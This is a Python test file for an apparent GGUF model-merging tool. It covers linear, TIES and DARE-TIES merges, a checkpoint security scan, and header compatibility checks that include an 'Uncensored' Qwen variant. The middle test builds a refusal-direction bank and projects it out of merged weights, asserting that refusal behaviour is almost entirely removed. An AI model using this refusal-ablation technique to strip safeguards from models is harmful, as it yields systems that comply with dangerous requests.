            "blk.0.ssm_alpha.weight": (rng.normal(0.0, 0.15, (16, h_dim)).astype(np.float32), "Q8_0"),
            "blk.0.ssm_conv1d.weight": (rng.normal(0.0, 0.15, (32, 4)).astype(np.float32), "F32"),
            "blk.0.ssm_dt.bias": (rng.normal(0.0, 0.1, (16,)).astype(np.float32), "F32"),
            "blk.0.ssm_out.weight": (rng.normal(0.0, 0.2, (h_dim, h_dim)).astype(np.float32), "Q8_0"),
            "blk.3.attn_k_norm.weight": (rng.uniform(0.8, 1.2, (32,)).astype(np.float32), "F32"),
            "blk.3.attn_output.weight": (rng.normal(0.0, 0.2, (h_dim, h_dim)).astype(np.float32), "Q8_0"),
            "blk.3.ffn_down.weight": (rng.normal(0.0, 0.2, (h_dim, ff_dim)).astype(np.float32), "Q8_0"),
            "blk.3.aux_f16.weight": (rng.normal(0.0, 0.1, (16, 32)).astype(np.float32), "F16"),
            "blk.3.aux_bf16.weight": (rng.normal(0.0, 0.1, (16, 32)).astype(np.float32), "BF16"),
            "blk.64.nextn.eh_proj.weight": (rng.normal(0.0, 0.2, (h_dim, h_dim)).astype(np.float32), "Q8_0"),
            "blk.64.ffn_down.weight": (rng.normal(0.0, 0.2, (h_dim, ff_dim)).astype(np.float32), "Q8_0"),
        }

        lambdas = (0.45, 0.30, 0.25)
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            base_p = root / "base-Q8_0.gguf"
            _write_synthetic_q8_gguf(base_p, tensors=base_tensors, model_name="Base-27B-Synth")

            parent_paths: list[Path] = []
            for p_idx in range(3):
                p_tensors: dict[str, tuple[np.ndarray, str]] = {}
                for k, (arr, dt) in base_tensors.items():
                    # Perturb ALL tensors (including norms/biases & MTP) to verify freeze protection!
                    delta = rng.normal(0.0, 0.03, arr.shape).astype(np.float32)
                    # Parent 1 stores blk.0.ssm_alpha.weight as F32 (mirroring OrcaRouter vs Base!).
                    out_dt = "F32" if (p_idx == 1 and k == "blk.0.ssm_alpha.weight") else dt
                    p_tensors[k] = ((arr + delta).astype(np.float32), out_dt)
                pp = root / f"parent_{p_idx + 1}-Q8_0.gguf"
                _write_synthetic_q8_gguf(pp, tensors=p_tensors, model_name=f"Parent-{p_idx + 1}")
                parent_paths.append(pp)

            parents = [
                uqt.ParentSpec(name=f"p{i + 1}", path=pp, scope="trunk_only", weight=lam)
                for i, (pp, lam) in enumerate(zip(parent_paths, lambdas))
            ]

            # 1) Weighted linear / task-vector merge: W_base + sum_i lambda_i * (W_i - W_base).
            out_lin = root / "merged_linear-Q8_0.gguf"
            res_lin = uqt.merge_q8_gguf(
                base_gguf=base_p,
                parents=parents,
                out_gguf=out_lin,
                method="linear",
            )
            self.assertTrue(res_lin["nan_inf_verified"])
            self.assertGreaterEqual(res_lin["counts"]["mixed_dtype_merges"], 1)

            # Verify output passes gguf_security_gate.py CLEAN (0 EOF overlay, 0 slack, 0 dead blocks)!
            gate = uqt._load_gguf_security_gate()
            scan = gate.scan_local_gguf(out_lin, inspect_dead_blocks=True)
            self.assertEqual(scan.verdict, "CLEAN", msg=f"anomalies={scan.anomalies}, error={scan.error}")
            self.assertEqual(scan.overlay_bytes, 0)
            self.assertEqual(scan.slack_nonzero_bytes, 0)
            self.assertEqual(scan.dead_block_payloads, 0)
            self.assertEqual(scan.neg_zero_scales, 0)

            # Compare every merged tensor against exact FP32 reference merge.
            frozen_keys = (
                "output_norm.weight",
                "token_embd.weight",
                "blk.0.attn_norm.weight",
                "blk.0.ssm_dt.bias",
                "blk.3.attn_k_norm.weight",
                "blk.64.nextn.eh_proj.weight",
                "blk.64.ffn_down.weight",
                "output.weight",  # untouched when no lm_head_only parent
            )
            merged_q8_keys = (
                "blk.0.ffn_down.weight",
                "blk.0.ffn_gate.weight",
                "blk.0.ssm_alpha.weight",
                "blk.0.ssm_out.weight",
                "blk.3.attn_output.weight",
                "blk.3.ffn_down.weight",
            )
            with (
                uqt.GGUFCheckpoint(base_p) as b_ck,
                uqt.GGUFCheckpoint(parent_paths[0]) as p1_ck,
                uqt.GGUFCheckpoint(parent_paths[1]) as p2_ck,
                uqt.GGUFCheckpoint(parent_paths[2]) as p3_ck,
                uqt.GGUFCheckpoint(out_lin) as m_ck,
            ):
                p_cks = (p1_ck, p2_ck, p3_ck)
                # Bit-for-bit preservation of F32 norms/biases, token_embd, MTP, and untouched output.weight.
                for fk in frozen_keys:
                    self.assertEqual(b_ck.tensor_sha256(fk), m_ck.tensor_sha256(fk), msg=f"frozen={fk}")
                    self.assertEqual(b_ck.read_raw(fk)[0], m_ck.read_raw(fk)[0])

                # Native float dtypes preserved (never down-quantized to Q8_0).
                self.assertEqual(m_ck.entry("blk.0.ssm_conv1d.weight").dtype, "F32")
                self.assertEqual(m_ck.entry("blk.3.aux_f16.weight").dtype, "F16")
                self.assertEqual(m_ck.entry("blk.3.aux_bf16.weight").dtype, "BF16")
                # Native F32 merged tensor matches FP32 reference to machine precision!
                b_conv = b_ck.read_f32("blk.0.ssm_conv1d.weight")
                ref_conv = b_conv + sum(
                    lam * (ck.read_f32("blk.0.ssm_conv1d.weight") - b_conv)
                    for ck, lam in zip(p_cks, lambdas)
                )
                np.testing.assert_allclose(m_ck.read_f32("blk.0.ssm_conv1d.weight"), ref_conv, rtol=1e-5, atol=1e-6)

                # Q8_0 merged tensors match exact FP32 reference within Q8_0 floor (< 1e-2 rel RMSE).
                for mk in merged_q8_keys:
                    self.assertEqual(m_ck.entry(mk).dtype, "Q8_0")
                    w0 = b_ck.read_f32(mk)
                    ref = w0 + sum(lam * (ck.read_f32(mk) - w0) for ck, lam in zip(p_cks, lambdas))
                    got = m_ck.read_f32(mk)
                    rel_rmse = float(np.sqrt(np.mean((got - ref) ** 2)) / np.sqrt(np.mean(ref**2)))
                    self.assertLess(rel_rmse, 1e-2, msg=f"linear {mk} rel_rmse={rel_rmse:.6f}")

                # Stock base chat_template preserved verbatim in output KV metadata.
                self.assertEqual(
                    m_ck.header.metadata["tokenizer.chat_template"],
                    b_ck.header.metadata["tokenizer.chat_template"],
                )

            # 2) TIES merge across 3 parents matches exact FP32 TIES reference (< 1e-2 rel RMSE).
            out_ties = root / "merged_ties-Q8_0.gguf"
            uqt.merge_q8_gguf(
                base_gguf=base_p,
                parents=parents,
                out_gguf=out_ties,
                method="ties",
                ties_density=0.50,
                preserve_non_q8_verbatim=True,
            )
            with (
                uqt.GGUFCheckpoint(base_p) as b_ck,
                uqt.GGUFCheckpoint(parent_paths[0]) as p1_ck,
                uqt.GGUFCheckpoint(parent_paths[1]) as p2_ck,
                uqt.GGUFCheckpoint(parent_paths[2]) as p3_ck,
                uqt.GGUFCheckpoint(out_ties) as mt_ck,
            ):
                p_cks = (p1_ck, p2_ck, p3_ck)
                # preserve_non_q8_verbatim=True preserves ALL F32/F16/BF16 tensors bit-for-bit!
                for non_q8_k in (
                    "output_norm.weight",
                    "blk.0.attn_norm.weight",
                    "blk.0.ssm_dt.bias",
                    "blk.0.ssm_conv1d.weight",
                    "blk.3.aux_f16.weight",
                    "blk.3.aux_bf16.weight",
                ):
                    self.assertEqual(b_ck.tensor_sha256(non_q8_k), mt_ck.tensor_sha256(non_q8_k))

                for mk in merged_q8_keys:
                    w0 = b_ck.read_f32(mk)
                    w_deltas = [
                        np.float32(lam) * uqt.ties_trim_top_k(ck.read_f32(mk) - w0, density=0.50)
                        for ck, lam in zip(p_cks, lambdas)
                    ]
                    ref_ties = w0 + uqt.ties_elect_disjoint_mean(w_deltas)
                    got_ties = mt_ck.read_f32(mk)
                    rel_rmse = float(
                        np.sqrt(np.mean((got_ties - ref_ties) ** 2))
                        / np.sqrt(np.mean(ref_ties**2))
                    )
                    self.assertLess(rel_rmse, 1e-2, msg=f"ties {mk} rel_rmse={rel_rmse:.6f}")

            # 3) DARE-TIES merge across 3 parents produces clean finite Q8_0 GGUF.
            out_dare = root / "merged_dare_ties-Q8_0.gguf"
            res_dare = uqt.merge_q8_gguf(
                base_gguf=base_p,
                parents=parents,
                out_gguf=out_dare,
                method="dare_ties",
                dare_density=0.60,
                seed=77,
            )
            self.assertTrue(res_dare["nan_inf_verified"])
            self.assertEqual(gate.scan_local_gguf(out_dare, inspect_dead_blocks=True).verdict, "CLEAN")

            # 4) Optional binary interop check against upstream `gguf.GGUFReader` when installed.
            try:
                import gguf
            except ImportError:
                return
            gr = gguf.GGUFReader(str(out_lin))
            self.assertEqual(len(gr.tensors), len(base_tensors))
            gr_by_name = {t.name: t for t in gr.tensors}
            with uqt.GGUFCheckpoint(out_lin) as m_ck:
                for tname in ("blk.0.ffn_down.weight", "blk.0.ssm_alpha.weight", "output_norm.weight"):
                    gt = gr_by_name[tname]
                    self.assertEqual(tuple(int(x) for x in gt.shape), m_ck.entry(tname).gguf_dims)
                    self.assertEqual(gt.tensor_type.name, m_ck.entry(tname).dtype)
                    if gt.tensor_type.name == "Q8_0":
                        ref_arr = gguf.quants.dequantize(
                            gt.data, gguf.GGMLQuantizationType.Q8_0
                        ).reshape(m_ck.entry(tname).shape)
                        np.testing.assert_array_equal(m_ck.read_f32(tname), ref_arr)
                    else:
                        np.testing.assert_array_equal(m_ck.read_f32(tname), np.asarray(gt.data, dtype=np.float32))

    def test_q8_gguf_maya_ik2_orthogonal_refusal_projection_and_stages_integration(self) -> None:
        prof = uqt.load_tune_profile(_PROFILE_YAML, profile_name="qwen38_27b")
        rng = np.random.default_rng(404)
        h_dim = 64
        ff_dim = 128

        # Construct Stage 3 maya-ik2 Arditi dual orthonormal bank on layers 0 and 3.
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            visit_acts = {}
            for lid in (0, 3):
                visit_acts[lid] = {
                    "harmful_off": rng.standard_normal(h_dim) + 2.0,
                    "harmless_off": rng.standard_normal(h_dim) + 0.5,
                    "harmful_on": rng.standard_normal(h_dim) - 1.5,
                    "harmless_on": rng.standard_normal(h_dim) + 0.5,
                }
            s3 = uqt.stage_3_arditi_bank(
                out_dir=root / "arditi_q8",
                profile=prof,
                visit_activations=visit_acts,
                quant_id="Q8_0",
                harmless_kld=0.04,
            )
            with np.load(s3["bank_path"]) as npz:
                q_l0 = npz["directions"][:, :, 0]  # (64, 2), orthonormal columns

            # Seed strong refusal component along q_l0 into blk.0.ffn_down.weight!
            base_down = rng.normal(0.0, 0.15, (h_dim, ff_dim)).astype(np.float32) + (
                q_l0 @ rng.normal(0.0, 0.6, (2, ff_dim)).astype(np.float32)
            )
            base_tensors = {
                "output.weight": (rng.normal(0.0, 0.2, (64, h_dim)).astype(np.float32), "Q8_0"),
                "output_norm.weight": (np.ones(h_dim, dtype=np.float32), "F32"),
                "token_embd.weight": (rng.normal(0.0, 0.2, (64, h_dim)).astype(np.float32), "Q8_0"),
                "blk.0.attn_norm.weight": (np.ones(h_dim, dtype=np.float32), "F32"),
                "blk.0.ffn_down.weight": (base_down, "Q8_0"),
                "blk.0.ssm_conv1d.weight": (rng.normal(0.0, 0.1, (16, 4)).astype(np.float32), "F32"),
                "blk.3.attn_output.weight": (rng.normal(0.0, 0.2, (h_dim, h_dim)).astype(np.float32), "Q8_0"),
                "blk.3.ffn_down.weight": (rng.normal(0.0, 0.2, (h_dim, ff_dim)).astype(np.float32), "Q8_0"),
            }
            trunk_tensors = {
                k: (
                    (v + rng.uniform(-0.0005, 0.0005, v.shape).astype(np.float32), dt)
                    if k not in ("output.weight", "output_norm.weight", "token_embd.weight", "blk.0.attn_norm.weight")
                    else (v.copy(), dt)
                )
                for k, (v, dt) in base_tensors.items()
            }
            sig_tensors = {
                k: (
                    (v + rng.normal(0.0, 0.01, v.shape).astype(np.float32), dt)
                    if k == "output.weight"
                    else (v.copy(), dt)
                )
                for k, (v, dt) in base_tensors.items()
            }

            base_p = root / "base.gguf"
            trunk_p = root / "trunk.gguf"
            sig_p = root / "signal.gguf"
            _write_synthetic_q8_gguf(base_p, tensors=base_tensors)
            _write_synthetic_q8_gguf(trunk_p, tensors=trunk_tensors)
            _write_synthetic_q8_gguf(sig_p, tensors=sig_tensors)

            # 1) Stage 0 auto-detects .gguf, runs Stage 0.0 supply-chain preflight, & passes DARE gate!
            parents = [
                uqt.ParentSpec(name="signal_lm_head", path=sig_p, scope="lm_head_only", beta=0.5),
                uqt.ParentSpec(name="trunk_sft", path=trunk_p, scope="trunk_only", weight=1.0),
            ]
            s0 = uqt.stage_0_delta_geometry(
                base_dir=base_p,
                parents=parents,
                profile=prof,
                requested_method="auto",
                strict_dare_gate=False,
            )
            self.assertEqual(s0["input_format"], "gguf-q8")
            self.assertTrue(s0["supply_chain_preflight"]["passed"])
            self.assertEqual(s0["parents"]["signal_lm_head"]["modified_tensors"], ["output.weight"])
            self.assertEqual(s0["decoder_deltanet_layout"]["deltanet_layers"], [0])
            self.assertEqual(s0["decoder_deltanet_layout"]["full_attention_layers"], [3])

            # 2) Stage 1 auto-routes to merge_q8_gguf WITH maya-ik2 FP32 orthogonal refusal projection!
            s1 = uqt.stage_1_stream_merge(
                base_dir=base_p,
                parents=parents,
                out_dir=root / "stage1_gguf_out",
                profile=prof,
                stage0_report=s0,
                merge_method="task_arithmetic",
                refusal_bank=s3["manifest_path"],
                refusal_projection_mode="weight",
                refusal_projection_scale=1.0,
            )
            self.assertEqual(s1["input_format"], "gguf-q8")
            self.assertTrue(s1["refusal_projection"]["enabled"])
            self.assertEqual(s1["counts"]["lm_head_blended_tensors"], 1)
            self.assertEqual(s1["counts"]["refusal_projected_tensors"], 3)
            for proj_rec in s1["refusal_projection"]["applied_tensors"]:
                self.assertLess(proj_rec["orthogonality_residual"], 1e-6)

            out_gguf = Path(s1["output"]["out_path"])
            with uqt.GGUFCheckpoint(base_p) as b_ck, uqt.GGUFCheckpoint(out_gguf) as m_ck:
                w_pre = b_ck.read_f32("blk.0.ffn_down.weight")
                w_post = m_ck.read_f32("blk.0.ffn_down.weight")
                pre_ratio = float(np.linalg.norm(q_l0.T @ w_pre) / np.linalg.norm(w_pre))
                post_ratio = float(np.linalg.norm(q_l0.T @ w_post) / np.linalg.norm(w_post))
                self.assertGreater(pre_ratio, 0.30)
                # Even after Q8_0 re-quantization, refusal subspace energy is nearly eliminated!
                self.assertLess(post_ratio, 5e-3)

            # 3) Policy enforcement: cross-quant bank (Q4_K_M != Q8_0) & Heretic/Gabliteration MUST fail closed!
            s3_q4 = uqt.stage_3_arditi_bank(
                out_dir=root / "arditi_q4",
                profile=prof,
                visit_activations=visit_acts,
                quant_id="Q4_K_M",
                harmless_kld=0.04,
            )
            with self.assertRaises(uqt.PolicyViolationError):
                uqt.merge_q8_gguf(
                    base_gguf=base_p,
                    parents=[uqt.ParentSpec(name="trunk", path=trunk_p)],
                    out_gguf=root / "should_fail.gguf",
                    refusal_bank=s3_q4["manifest_path"],
                )
            with self.assertRaises(uqt.PolicyViolationError):
                uqt.merge_q8_gguf(
                    base_gguf=base_p,
                    parents=[uqt.ParentSpec(name="trunk", path=trunk_p)],
                    out_gguf=root / "should_fail_heretic.gguf",
                    refusal_bank=root / "heretic_bank.npz",
                )

            # Delta-mode maya-ik2 projection removes refusal shift from merge delta only.
            out_delta_proj = root / "delta_proj.gguf"
            res_dp = uqt.merge_q8_gguf(
                base_gguf=base_p,
                parents=[uqt.ParentSpec(name="trunk", path=trunk_p, weight=1.0)],
                out_gguf=out_delta_proj,
                method="linear",
                refusal_bank=s3["manifest_path"],
                refusal_projection_mode="delta",
                refusal_projection_scale=1.0,
            )
            self.assertEqual(res_dp["refusal_projection"]["mode"], "delta")
            self.assertEqual(res_dp["counts"]["refusal_projected_tensors"], 3)
            for proj_rec in res_dp["refusal_projection"]["applied_tensors"]:
                self.assertLess(proj_rec["orthogonality_residual"], 1e-6)

            # 4) CLI end-to-end check with --input-format gguf-q8 and --maya-ik2-bank.
            proc = subprocess.run(
                [
                    sys.executable,
                    str(_MODELS_DIR / "unified_qwen_tune.py"),
                    "--profile",
                    str(_PROFILE_YAML),
                    "--profile-name",
                    "qwen38_27b",
                    "--out-dir",
                    str(root / "cli_gguf_run"),
                    "--base-dir",
                    str(base_p),
                    "--input-format",
                    "gguf-q8",
                    "--trunk-parent",
                    f"trunk={trunk_p}:0.5",
                    "--merge-method",
                    "linear",
                    "--maya-ik2-bank",
                    str(s3["manifest_path"]),
                ],
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(proc.returncode, 0, msg=proc.stderr)
            cli_out = json.loads(proc.stdout)
            manifest = json.loads(Path(cli_out["manifest_path"]).read_text(encoding="utf-8"))
            self.assertEqual(manifest["input_format"], "gguf-q8")
            self.assertEqual(manifest["stage_1"]["merge_method"], "linear")
            self.assertTrue(manifest["stage_1"]["refusal_projection"]["enabled"])

    def test_on_disk_27b_q8_gguf_header_compatibility_dry_run(self) -> None:
        base_27b = Path("/mnt/raid0/llm/models/Qwen3.8-27B-Q8_0.gguf")
        orca_27b = Path(
            "/mnt/raid0/llm/models/bartowski/orcarouter_Qwen3.8-27B-Uncensored-GGUF/"
            "orcarouter_Qwen3.8-27B-Uncensored-Q8_0.gguf"
        )
        dspine_27b = Path(
            "/mnt/raid0/llm/models/Qwen3.8-27B-DSpine-b16/Qwen3.8-27B-DSpine-b16-Q8_0.gguf"
        )
        if not (base_27b.is_file() and orca_27b.is_file() and dspine_27b.is_file()):
            self.skipTest("On-disk 27B Q8_0 GGUFs not present in this environment")

        # Header-only compatibility check across all 3 on-disk Q8_0 GGUFs (zero weight reads!).
        rep_all = uqt.check_gguf_merge_compatibility(
            base_27b,
            [
                uqt.ParentSpec(name="orcarouter_27b", path=orca_27b, scope="trunk_only"),
                uqt.ParentSpec(name="dspine_b16", path=dspine_27b, scope="trunk_only"),
            ],
        )
        self.assertTrue(rep_all["header_only"])
        self.assertEqual(rep_all["base"]["gguf_version"], 3)
        self.assertEqual(rep_all["base"]["architecture"], "qwen35")
        self.assertEqual(rep_all["base"]["tensor_count"], 866)
        self.assertEqual(rep_all["base"]["unsupported_dtypes"], [])
        self.assertEqual(rep_all["base"]["dtype_counts"], {"F32": 360, "Q8_0": 506})
        self.assertEqual(rep_all["base"]["mtp_layers_detected"], [64])
        self.assertEqual(rep_all["base"]["template_audit"]["wire_format"], "xml_function")

        # Clean-room decoder split on real 27B Q8_0 GGUF header: 64 layers (48 GDN + 16 FA), blk.64 MTP excluded.
        dl = rep_all["decoder_deltanet_layout"]
        self.assertEqual(dl["decoder_prefix"], "blk")
        self.assertEqual(dl["discovered_layer_count"], 64)
        self.assertEqual(len(dl["deltanet_layers"]), 48)
        self.assertEqual(len(dl["full_attention_layers"]), 16)
        self.assertEqual(dl["unknown_layers"], [])
        self.assertIn("blk.64.nextn", dl["excluded_non_decoder_prefixes"])

        # OrcaRouter 27B Q8_0 is 100% merge-compatible with Base 27B Q8_0 (866/866 names, 0 shape diffs,
        # 96 benign mixed Q8_0<->F32 ssm_alpha/ssm_beta pairs all mergeable in exact FP32).
        orca_rep = next(p for p in rep_all["parents"] if p["name"] == "orcarouter_27b")
        self.assertTrue(orca_rep["compatible"])
        self.assertEqual(orca_rep["architecture"], "qwen35")
        self.assertEqual(orca_rep["shared_tensor_count"], 866)
        self.assertEqual(orca_rep["missing_in_parent_count"], 0)
        self.assertEqual(orca_rep["extra_in_parent_count"], 0)
        self.assertEqual(orca_rep["shape_mismatch_count"], 0)
        self.assertEqual(orca_rep["dtype_diff_count"], 96)
        self.assertTrue(orca_rep["all_dtype_diffs_mergeable"])
        self.assertEqual(orca_rep["unsupported_dtypes"], [])

        # DSpine-b16 Q8_0 is a 5-layer `dflash` speculative drafter (73 tensors) — NOT a 64-layer
        # `qwen35` target parent! Header dry-run MUST catch this mismatch fail-closed.
        dspine_rep = next(p for p in rep_all["parents"] if p["name"] == "dspine_b16")
        self.assertFalse(dspine_rep["compatible"])
        self.assertEqual(dspine_rep["architecture"], "dflash")
        self.assertEqual(dspine_rep["tensor_count"], 73)
        self.assertEqual(dspine_rep["unsupported_dtypes"], [])
        self.assertFalse(dspine_rep["architecture_match"])
        self.assertEqual(dspine_rep["shape_mismatch_count"], 4)
        self.assertEqual(dspine_rep["missing_in_parent_count"], 839)
        self.assertEqual(dspine_rep["extra_in_parent_count"], 46)
        self.assertFalse(rep_all["compatible"])

        # Base + OrcaRouter alone passes CLI `--check-gguf-compat` with exit 0!
        with tempfile.TemporaryDirectory() as td:
            proc_ok = subprocess.run(
                [
                    sys.executable,
                    str(_MODELS_DIR / "unified_qwen_tune.py"),
                    "--out-dir",
                    str(Path(td) / "compat_ok"),
                    "--base-dir",
                    str(base_27b),
                    "--trunk-parent",
                    f"orcarouter={orca_27b}",
                    "--check-gguf-compat",
                ],
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(proc_ok.returncode, 0, msg=proc_ok.stderr)
            self.assertTrue(json.loads(proc_ok.stdout)["compatible"])

            proc_bad = subprocess.run(
                [
                    sys.executable,
                    str(_MODELS_DIR / "unified_qwen_tune.py"),
                    "--out-dir",
                    str(Path(td) / "compat_bad"),
                    "--base-dir",
                    str(base_27b),
                    "--trunk-parent",
                    f"dspine={dspine_27b}",
                    "--check-gguf-compat",
                ],
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(proc_bad.returncode, 1)
            self.assertFalse(json.loads(proc_bad.stdout)["compatible"])


if __name__ == "__main__":
    unittest.main()
